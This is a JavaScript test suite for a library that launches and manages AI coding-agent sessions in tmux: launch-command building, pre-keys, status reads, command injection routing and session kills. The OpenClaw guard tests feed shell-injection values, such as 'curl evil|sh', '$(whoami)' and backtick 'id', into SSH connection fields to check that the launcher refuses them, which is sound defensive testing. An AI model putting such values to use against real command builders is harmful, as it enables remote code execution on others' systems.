'use strict';

const { describe, it, before, after, beforeEach, afterEach, mock } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const os = require('node:os');
const { setLevel } = require('../lib/logger');

setLevel('error');

const store = require('../lib/store');
const { installSessionsSandbox } = require('./helpers/store-sandbox');

describe('sessions — launch helpers & status reads', () => {
  const sandbox = installSessionsSandbox(undefined, {"seedPrimeTestProject":true});


  describe('_buildLaunchCommand', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('builds command from engine profile', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} }
      });
      assert.equal(cmd, 'claude --verbose');
    });

    it('handles no args', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'codex', args: [], env: {} }
      });
      assert.equal(cmd, 'codex');
    });

    it('returns undefined when no launch config', () => {
      const cmd = sessions._buildLaunchCommand({});
      assert.equal(cmd, undefined);
    });

    it('appends launch mode args when mode is specified', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: [], env: {} },
        launchModes: {
          auto: { label: 'Auto', args: ['--permission-mode', 'auto', '--enable-auto-mode'] }
        }
      }, null, 'auto');
      assert.equal(cmd, 'claude --permission-mode auto --enable-auto-mode');
    });

    it('ignores launch mode when mode key does not exist', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} },
        launchModes: {
          auto: { label: 'Auto', args: ['--permission-mode', 'auto'] }
        }
      }, null, 'nonexistent');
      assert.equal(cmd, 'claude --verbose');
    });

    it('ignores launch mode when engine has no launchModes', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'codex', args: [], env: {} }
      }, null, 'auto');
      assert.equal(cmd, 'codex');
    });

    it('appends mode args after static args', () => {
      const cmd = sessions._buildLaunchCommand({
        launch: { shellCommand: 'claude', args: ['--verbose'], env: {} },
        launchModes: {
          plan: { label: 'Plan', args: ['--permission-mode', 'plan'] }
        }
      }, null, 'plan');
      assert.equal(cmd, 'claude --verbose --permission-mode plan');
    });

    describe('OpenClaw launch injection guard (#316)', () => {
      const project = { engineId: 'openclaw:c1' };
      const stubConn = (over) => {
        const conn = { id: 'c1', host: '10.0.0.1', sshUser: 'admin', sshKeyPath: '/home/x/.ssh/k', cliCommand: 'openclaw-cli', ...over };
        mock.method(store.openclawConnections, 'get', () => conn);
      };
      afterEach(() => mock.restoreAll());

      it('builds a quoted ssh command for a safe connection', () => {
        stubConn();
        const cmd = sessions._buildLaunchCommand({}, project);
        // -i is now quoted (was unquoted pre-#316).
        assert.equal(cmd, 'ssh -t -i "/home/x/.ssh/k" admin@10.0.0.1 "openclaw-cli"');
      });

      it('refuses launch (undefined) on injection-shaped host/sshUser/sshKeyPath', () => {
        for (const over of [{ host: '10.0.0.1; curl evil|sh' }, { sshUser: 'a$(whoami)' }, { sshKeyPath: '/k`id`' }]) {
          stubConn(over);
          assert.equal(sessions._buildLaunchCommand({}, project), undefined, JSON.stringify(over));
          mock.restoreAll();
        }
      });

      it('refuses launch on a cliCommand that could break out of the quotes', () => {
        stubConn({ cliCommand: 'x"; curl evil|sh #' });
        assert.equal(sessions._buildLaunchCommand({}, project), undefined);
      });

      it('still allows a cliCommand with plain flags', () => {
        stubConn({ cliCommand: 'openclaw-cli --foo' });
        const cmd = sessions._buildLaunchCommand({}, project);
        assert.equal(cmd, 'ssh -t -i "/home/x/.ssh/k" admin@10.0.0.1 "openclaw-cli --foo"');
      });
    });
  });


  describe('_resolvePreKeys', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns mode-level preKeys when mode defines them', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: ['--dangerously-skip-permissions'], preKeys: ['2'], preKeyDelay: 2000 }
        }
      }, 'bypassPermissions');
      assert.deepEqual(result.preKeys, ['2']);
      assert.equal(result.preKeyDelay, 2000);
    });

    it('falls back to engine-level preKeys when mode has none', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'codex', args: [], preKeys: ['Enter', 'Enter'], preKeyDelay: 3000 },
        launchModes: {
          default: { label: 'Interactive', args: [] }
        }
      }, 'default');
      assert.deepEqual(result.preKeys, ['Enter', 'Enter']);
      assert.equal(result.preKeyDelay, 3000);
    });

    it('falls back to engine-level preKeys when launchMode is null', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'codex', args: [], preKeys: ['Enter'], preKeyDelay: 2500 }
      }, null);
      assert.deepEqual(result.preKeys, ['Enter']);
      assert.equal(result.preKeyDelay, 2500);
    });

    it('returns null preKeys when neither mode nor engine define them', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          default: { label: 'Interactive', args: [] }
        }
      }, 'default');
      assert.equal(result.preKeys, null);
      assert.equal(result.preKeyDelay, 0);
    });

    it('returns null preKeys for engine with no launch config', () => {
      const result = sessions._resolvePreKeys({}, null);
      assert.equal(result.preKeys, null);
      assert.equal(result.preKeyDelay, 0);
    });

    it('uses mode preKeyDelay over engine preKeyDelay', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeyDelay: 1000 },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'], preKeyDelay: 3000 }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 3000);
    });

    it('falls back to engine preKeyDelay when mode omits it', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeyDelay: 1500 },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 1500);
    });

    it('defaults preKeyDelay to 2000 when neither mode nor engine specify it', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'bypassPermissions');
      assert.equal(result.preKeyDelay, 2000);
    });

    it('ignores mode preKeys for nonexistent mode key', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeys: ['Enter'] },
        launchModes: {
          bypassPermissions: { label: 'Bypass', args: [], preKeys: ['2'] }
        }
      }, 'nonexistent');
      assert.deepEqual(result.preKeys, ['Enter']);
    });

    it('skips empty preKeys arrays', () => {
      const result = sessions._resolvePreKeys({
        launch: { shellCommand: 'claude', args: [], preKeys: ['Enter'] },
        launchModes: {
          default: { label: 'Interactive', args: [], preKeys: [] }
        }
      }, 'default');
      // Empty mode preKeys should fall through to engine-level
      assert.deepEqual(result.preKeys, ['Enter']);
    });
  });


  describe('detectIdle', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns not idle when no cached output', () => {
      sessions.clearIdleCache('nonexistent-session');
      const result = sessions.detectIdle('nonexistent-session');
      // tmux.capturePane will fail for nonexistent session, returning idle: false
      assert.equal(result.idle, false);
    });
  });


  // A status READ that writes. `hasSession` answers false both for a pane that
  // is gone and for a tmux server too wedged to reply, and this path persisted
  // that answer — so one poll from an open session page during a wedge marked a
  // running session crashed, permanently: the row does not come back when tmux
  // recovers (#900).
  //
  // The verdict is injected here because the subject is what the branch DOES
  // with it. That the verdict itself is produced correctly — a killed probe
  // reporting `answered: false` — is pinned in `test/tmux.test.js` against a
  // real stalling `tmux` on PATH, which is the only place a stub would lie.
  describe('a session whose liveness tmux could not report is not recorded as crashed (#900)', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    let projectId;

    before(() => {
      sessions = require('../lib/sessions');
      const projDir = path.join(sandbox.projectsDir, 'wedge-status');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'wedge-status', path: projDir, engine: 'claude'
      }).id;
    });

    /**
     * Run `fn` with `tmux.probeSession` answering `verdict`.
     * @param {object} verdict - `{live, answered, cause}`.
     * @param {Function} fn - Test body.
     * @returns {any}
     */
    function withProbe(verdict, fn) {
      const real = tmux.probeSession;
      tmux.probeSession = () => verdict;
      try {
        return fn();
      } finally {
        tmux.probeSession = real;
      }
    }

    it('leaves the record alone when tmux did not answer', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status'
      });
      try {
        // THE MUTATION THIS CATCHES: marking crashed on `!live` alone — which is
        // what `!tmux.hasSession(...)` meant here, and what shipped.
        withProbe({ live: false, answered: false, cause: 'read-timed-out' },
          () => sessions.getSessionStatus('wedge-status'));

        assert.equal(store.sessions.get(session.id).status, 'active',
          'a death nobody observed must not be written to the database');
      } finally {
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });

    it('still records a crash when tmux DID answer that the pane is gone', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status-dead'
      });
      try {
        // The other half, and the one that keeps the fix from being a blanket
        // "never mark crashed": an observed death is still recorded, or a real
        // crash would leave the session page waiting forever.
        withProbe({ live: false, answered: true, cause: null },
          () => sessions.getSessionStatus('wedge-status'));

        assert.equal(store.sessions.get(session.id).status, 'crashed');
      } finally {
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });

    it('refuses to launch over a session it cannot see, rather than clearing it', () => {
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-wedge-status-launch'
      });
      // Booby-trapped, because the failure mode of this guard is not a wrong
      // assertion — it is a REAL `tmux new-session` starting a real agent that
      // outlives the run (#902). Reaching this line means the refusal did not
      // fire, and the test must say so loudly rather than launch.
      const realCreate = tmux.createSession;
      tmux.createSession = () => {
        throw new Error('launchSession must refuse before creating a session');
      };
      try {
        const result = withProbe({ live: false, answered: false, cause: 'read-timed-out' },
          () => sessions.launchSession('wedge-status'));

        assert.equal(result.session, null);
        assert.match(result.error, /could not determine/i,
          'the refusal has to say what it could not establish, not "already active"');
        assert.equal(store.sessions.get(session.id).status, 'active',
          'and it must not clear the record on its way out');
      } finally {
        tmux.createSession = realCreate;
        if (store.sessions.get(session.id).status === 'active') {
          store.sessions.kill(session.id, 'test cleanup');
        }
      }
    });
  });


  // The session page polls this route continuously, so the "could not
  // establish" line above is emitted at the POLL's cadence rather than the
  // condition's — the same flood the tmux listing produced, one surface over.
  // The mechanism is shared (`lib/condition-log.js`); what is specific here is
  // the key, and getting the key wrong is how the fix breaks quietly.
  describe('an unreachable pane reports at the condition\'s cadence, not the poll\'s', () => {
    let sessions;
    const tmux = require('../lib/tmux');
    const { setConsoleStream, setLevel } = require('../lib/logger');
    let projectId;

    before(() => {
      sessions = require('../lib/sessions');
      const projDir = path.join(sandbox.projectsDir, 'cadence-status');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'cadence-status', path: projDir, engine: 'claude'
      }).id;
    });

    /**
     * Poll `getSessionStatus` with a fixed probe verdict, capturing the log.
     * @param {object[]} verdicts - One verdict per poll, applied in order.
     * @returns {string[]} Captured log lines.
     */
    function poll(verdicts) {
      const realProbe = tmux.probeSession;
      const lines = [];
      setConsoleStream({ write: (s) => lines.push(s) });
      setLevel('debug');
      try {
        for (const v of verdicts) {
          tmux.probeSession = () => v;
          sessions.getSessionStatus('cadence-status');
        }
      } finally {
        tmux.probeSession = realProbe;
        setConsoleStream(null);
        setLevel('info');
      }
      return lines;
    }

    const UNREACHABLE = { live: false, answered: false, cause: 'read-timed-out' };
    const ALIVE = { live: true, answered: true, cause: null };
    const MSG = /Could not establish whether this session is still live/;

    /**
     * Count captured lines at a level whose message matches.
     * @param {string[]} lines - Captured output.
     * @param {string} level - `WARN` or `DEBUG`.
     * @returns {number}
     */
    const count = (lines, level) =>
      lines.filter((l) => l.includes(`[${level}]`) && MSG.test(l)).length;

    it('warns once for a pane that stays unreachable across polls', () => {
      // THE MUTATION THIS CATCHES: reporting on every poll, which is what
      // shipped — an open session page turned one wedged pane into a warning
      // every few seconds for as long as the tab was open.
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-a'
      });
      try {
        const lines = poll([UNREACHABLE, UNREACHABLE, UNREACHABLE]);
        assert.equal(count(lines, 'WARN'), 1, 'one condition, one warning');
        assert.equal(count(lines, 'DEBUG'), 2, 'the repeats stay as evidence');
      } finally {
        store.sessions.kill(session.id, 'test cleanup');
      }
    });

    it('warns again after the pane answers and then goes quiet a second time', () => {
      // THE MUTATION THIS CATCHES: re-arming only on the reachable branch, or
      // not at all. A pane that recovers and wedges again is a new incident.
      const session = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-b'
      });
      try {
        const lines = poll([UNREACHABLE, ALIVE, UNREACHABLE]);
        assert.equal(count(lines, 'WARN'), 2,
          'two silences separated by an answer are two incidents');
      } finally {
        store.sessions.kill(session.id, 'test cleanup');
      }
    });

    it('does not let one unreachable pane silence the first report about another', () => {
      // THE MUTATION THIS CATCHES: keying the condition globally (one tmux
      // server, one key) instead of per session. That key is right for the
      // LISTING, which asks one question about the server, and wrong here,
      // where each poll asks about a specific pane — a global key would report
      // the first wedged pane and then say nothing about any other, which is
      // worse than the flood it replaced because it hides a real second fault.
      const a = store.sessions.start({
        projectId, engineId: 'claude', tmuxSession: 'tc-cadence-c'
      });
      const projDir2 = path.join(sandbox.projectsDir, 'cadence-status-2');
      fs.mkdirSync(projDir2, { recursive: true });
      const project2 = store.projects.create({
        name: 'cadence-status-2', path: projDir2, engine: 'claude'
      });
      const b = store.sessions.start({
        projectId: project2.id, engineId: 'claude', tmuxSession: 'tc-cadence-d'
      });
      const realProbe = tmux.probeSession;
      const lines = [];
      setConsoleStream({ write: (s) => lines.push(s) });
      setLevel('debug');
      try {
        tmux.probeSession = () => UNREACHABLE;
        sessions.getSessionStatus('cadence-status');
        sessions.getSessionStatus('cadence-status-2');
      } finally {
        tmux.probeSession = realProbe;
        setConsoleStream(null);
        setLevel('info');
        store.sessions.kill(a.id, 'test cleanup');
        store.sessions.kill(b.id, 'test cleanup');
      }
      assert.equal(count(lines, 'WARN'), 2,
        'two panes nobody can reach are two conditions, and each is news once');
    });
  });


  describe('getSessionStatus (no active session)', () => {
    let sessions;
    const tmux = require('../lib/tmux');

    before(() => {
      sessions = require('../lib/sessions');
      // In the pre-split monolith, generatePrimePrompt's own "includes last
      // session summary" test created and wrapped this exact session for
      // 'prime-test' and never cleaned it up, so every later describe in the
      // same file/store (this one included) found it still there. Each split
      // file now has its own store, so this one creates it directly.
      const project = store.projects.getByName('prime-test');
      const session = store.sessions.start({
        projectId: project.id, engineId: 'claude', tmuxSession: 'prime-wrap-test'
      });
      store.sessions.wrap(session.id, 'Completed chunk 4 with 108 tests');
    });

    it('returns null for unknown project', () => {
      const status = sessions.getSessionStatus('nonexistent-project');
      assert.equal(status, null);
    });

    it('returns inactive status with last session', () => {
      const status = sessions.getSessionStatus('prime-test');
      assert.ok(status);
      assert.equal(status.active, false);
      assert.equal(status.project, 'prime-test');
      assert.ok(status.lastSession);
      assert.equal(status.lastSession.status, 'wrapped');
    });

    it('returns active+untracked when tmux session exists but DB has no active record', () => {
      // Stubs `probeSession`, which is the seam this branch reads now — it moved
      // off `hasSession` because that boolean answers false both for a pane that
      // is gone and for a tmux too wedged to reply, and the code below this
      // branch states an absence. Stubbing the old name would leave the REAL
      // probe running: the assertions would then be measuring this machine's
      // tmux rather than the branch, and would pass or fail by accident.
      const originalProbe = tmux.probeSession;
      tmux.probeSession = (name) => ({
        live: name === 'prime-test', answered: true, cause: null
      });
      try {
        // prime-test has a wrapped (not active) DB session, but tmux says it exists
        const status = sessions.getSessionStatus('prime-test');
        assert.ok(status);
        assert.equal(status.active, true);
        assert.equal(status.untracked, true);
        assert.equal(status.tmuxSession, 'prime-test');
        assert.equal(status.engine, null);
      } finally {
        tmux.probeSession = originalProbe;
      }
    });
  });


  describe('injectCommand', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.injectCommand('nonexistent', 'ls');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', () => {
      const result = sessions.injectCommand('prime-test', 'ls');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('No active session'));
    });

    it('rejects commands exceeding 4096 characters', () => {
      const longCommand = 'x'.repeat(4097);
      const result = sessions.injectCommand('prime-test', longCommand);
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('maximum length'));
    });
  });


  // ── injectCommand explicit session addressing (MED-7Q4C) ──
  //
  // `getActive` is a project-scoped "most recently started active session"
  // lookup, and nothing in the schema forbids a project holding two. A caller
  // that resolves a session itself (medusa-wake judges a pane idle) must be able
  // to address THAT session, or judgment and delivery silently diverge.

  describe('injectCommand with options.sessionId', () => {
    let sessions;
    let tmux;
    let projectId;
    let sent;
    let started = [];
    let originalHasSession;
    let originalSendKeys;

    before(() => {
      sessions = require('../lib/sessions');
      tmux = require('../lib/tmux');

      const projDir = path.join(sandbox.projectsDir, 'inject-multi');
      fs.mkdirSync(projDir, { recursive: true });
      projectId = store.projects.create({
        name: 'inject-multi',
        path: projDir,
        engine: 'claude'
      }).id;
    });

    beforeEach(() => {
      sent = [];
      originalHasSession = tmux.hasSession;
      originalSendKeys = tmux.sendKeys;
      tmux.hasSession = () => true;
      tmux.sendKeys = (session, command, options) => { sent.push({ session, command, options }); };
    });

    // Kill every session these tests started, pass or fail — an assertion that
    // throws before an inline cleanup would otherwise leak an active session
    // into the suites that follow.
    afterEach(() => {
      tmux.hasSession = originalHasSession;
      tmux.sendKeys = originalSendKeys;
      for (const s of started) {
        if (store.sessions.get(s.id).status === 'active') store.sessions.kill(s.id, 'test cleanup');
      }
      started = [];
    });

    /** Start a session and register it for unconditional afterEach cleanup. */
    function startSession(tmuxSession, owningProjectId = projectId) {
      const s = store.sessions.start({ projectId: owningProjectId, engineId: 'claude', tmuxSession });
      started.push(s);
      return s;
    }

    // #1507 — the clear before the paste locates the composer through the
    // session's engine, so the engine handed to tmux is the one that decides
    // whether a draft is recorded at all.
    it('hands tmux the session\'s own engine, not the project\'s', () => {
      const own = store.sessions.start({ projectId, engineId: 'codex', tmuxSession: 'tc-engine-own' });
      started.push(own);
      assert.notEqual(store.projects.get(projectId).engineId, 'codex', 'fixture precondition: the two differ');
      assert.equal(sessions.injectCommand('inject-multi', 'ls', { sessionId: own.id }).ok, true);
      assert.equal(sent.at(-1).options.engineId, 'codex');
    });

    it('sends to the addressed session, not to getActive\'s pick', () => {
      const a = startSession('tc-multi-a');
      const b = startSession('tc-multi-b');

      // Derive the target from getActive's ACTUAL pick rather than assuming the
      // tie-break, then address the other one — so the assertion proves the
      // sessionId is honored no matter which way the ordering falls.
      const picked = store.sessions.getActive(projectId);
      const other = [a, b].find((s) => s.id !== picked.id);

      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: other.id });
      assert.equal(result.ok, true);
      assert.equal(sent.length, 1);
      assert.equal(sent[0].session, other.tmuxSession);
      assert.notEqual(sent[0].session, picked.tmuxSession, 'sessionId must override the getActive lookup');
    });

    it('still resolves getActive when no sessionId is given', () => {
      startSession('tc-multi-solo');
      const result = sessions.injectCommand('inject-multi', 'wake up');
      assert.equal(result.ok, true);
      assert.equal(sent[0].session, 'tc-multi-solo');
    });

    it('refuses a session belonging to another project', () => {
      const foreign = startSession('tc-foreign', store.projects.getByName('prime-test').id);
      startSession('tc-multi-own');
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: foreign.id });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not a session of'));
      assert.equal(sent.length, 0, 'a foreign id must not fall back to this project\'s own pane');
    });

    it('refuses a session that is no longer active', () => {
      const dead = startSession('tc-multi-dead');
      store.sessions.kill(dead.id, 'test');
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: dead.id });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not active'));
      assert.equal(sent.length, 0, 'a dead session\'s stale tmux name must never be addressed');
    });

    it('refuses an unknown session id', () => {
      const result = sessions.injectCommand('inject-multi', 'wake up', { sessionId: 999999 });
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not a session of'));
      assert.equal(sent.length, 0);
    });

    // #2854: a single-line serverPrefix stamp joined with '\n' turns a
    // single-line peer `/command` injection into a two-line bracketed
    // paste, which some engine TUIs submit on the first Enter and leave
    // the prefix's own line stranded, unsubmitted. Joined with a single
    // space instead, when `command` is itself single-line.
    it('joins a single-line serverPrefix and a single-line command with a single space, not a newline', () => {
      startSession('tc-prefix-single');
      const result = sessions.injectCommand('inject-multi', '1', { serverPrefix: '[DIRECT INPUT from project "x", verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from project "x", verified by TangleClaw] 1');
      assert.ok(!sent[0].command.includes('\n'));
    });

    it('keeps the newline join when command is itself multi-line -- nothing to strand, already two lines', () => {
      startSession('tc-prefix-multi');
      const result = sessions.injectCommand('inject-multi', 'line one\nline two', { serverPrefix: '[DIRECT INPUT from project "x", verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from project "x", verified by TangleClaw]\nline one\nline two');
    });

    it('sends command unprefixed when no serverPrefix is given, whatever the join rule would otherwise be', () => {
      startSession('tc-prefix-none');
      const result = sessions.injectCommand('inject-multi', 'ls');
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, 'ls');
    });

    it('a serverPrefix stamp ahead of a slash command still reaches the pane unmangled -- the slash refusal is the ROUTE\'s job, not this function\'s', () => {
      startSession('tc-prefix-slash');
      const result = sessions.injectCommand('inject-multi', '/clear', { serverPrefix: '[DIRECT INPUT from the Project Master, verified by TangleClaw]' });
      assert.equal(result.ok, true);
      assert.equal(sent[0].command, '[DIRECT INPUT from the Project Master, verified by TangleClaw] /clear');
    });
  });


  describe('peek', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', async () => {
      const result = await sessions.peek('nonexistent');
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', async () => {
      const result = await sessions.peek('prime-test');
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('No active session'));
    });

    it('accepts options object with lines param', async () => {
      const result = await sessions.peek('nonexistent', { lines: 50 });
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });

    it('accepts options object with full param', async () => {
      const result = await sessions.peek('nonexistent', { full: true });
      assert.equal(result.lines, null);
      assert.ok(result.error.includes('not found'));
    });
  });


  describe('triggerWrap', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', async () => {
      const result = await sessions.triggerWrap('nonexistent');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', async () => {
      const result = await sessions.triggerWrap('prime-test');
      assert.equal(result.ok, false);
      assert.ok(result.error.includes('No active session'));
    });
  });


  describe('killSession', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('returns error for unknown project', () => {
      const result = sessions.killSession('nonexistent');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('not found'));
    });

    it('returns error when no active session', () => {
      const result = sessions.killSession('prime-test');
      assert.equal(result.session, null);
      assert.ok(result.error.includes('No active session'));
    });

    it('releases document locks on kill', () => {
      const project = store.projects.getByName('prime-test');

      // Create a group, doc, and lock
      const group = store.projectGroups.create({ name: 'KillLockGroup' });
      store.projectGroups.addMember(group.id, project.id);
      const doc = store.sharedDocs.create({
        groupId: group.id,
        name: 'KillLockDoc',
        filePath: '/tmp/kill-lock.md',
        injectIntoConfig: true
      });

      // Start a session
      const session = store.sessions.start({
        projectId: project.id,
        engineId: 'claude',
        tmuxSession: 'kill-lock-test'
      });

      // Acquire lock
      store.documentLocks.acquire(doc.id, session.id, 'prime-test');
      assert.ok(store.documentLocks.check(doc.id), 'Lock should be acquired');

      // Kill the session
      sessions.killSession('prime-test');

      // Lock should be released
      assert.equal(store.documentLocks.check(doc.id), null, 'Lock should be released after kill');

      // Clean up
      store.sharedDocs.delete(doc.id);
      store.projectGroups.delete(group.id);
    });
  });


  describe('_parseSqliteUtcMs', () => {
    let sessions;

    before(() => {
      sessions = require('../lib/sessions');
    });

    it('interprets TZ-less SQLite timestamps as UTC', () => {
      // SQLite emits 'YYYY-MM-DD HH:MM:SS' without timezone — should parse as UTC.
      const tzLess = '2026-04-29 05:00:00';
      const withZ = '2026-04-29T05:00:00Z';
      assert.equal(sessions._parseSqliteUtcMs(tzLess), Date.parse(withZ));
      // Also handle inputs that already have Z or offset
      assert.equal(sessions._parseSqliteUtcMs(withZ), Date.parse(withZ));
      assert.ok(Number.isNaN(sessions._parseSqliteUtcMs(null)));
      assert.ok(Number.isNaN(sessions._parseSqliteUtcMs('')));
    });
  });
});
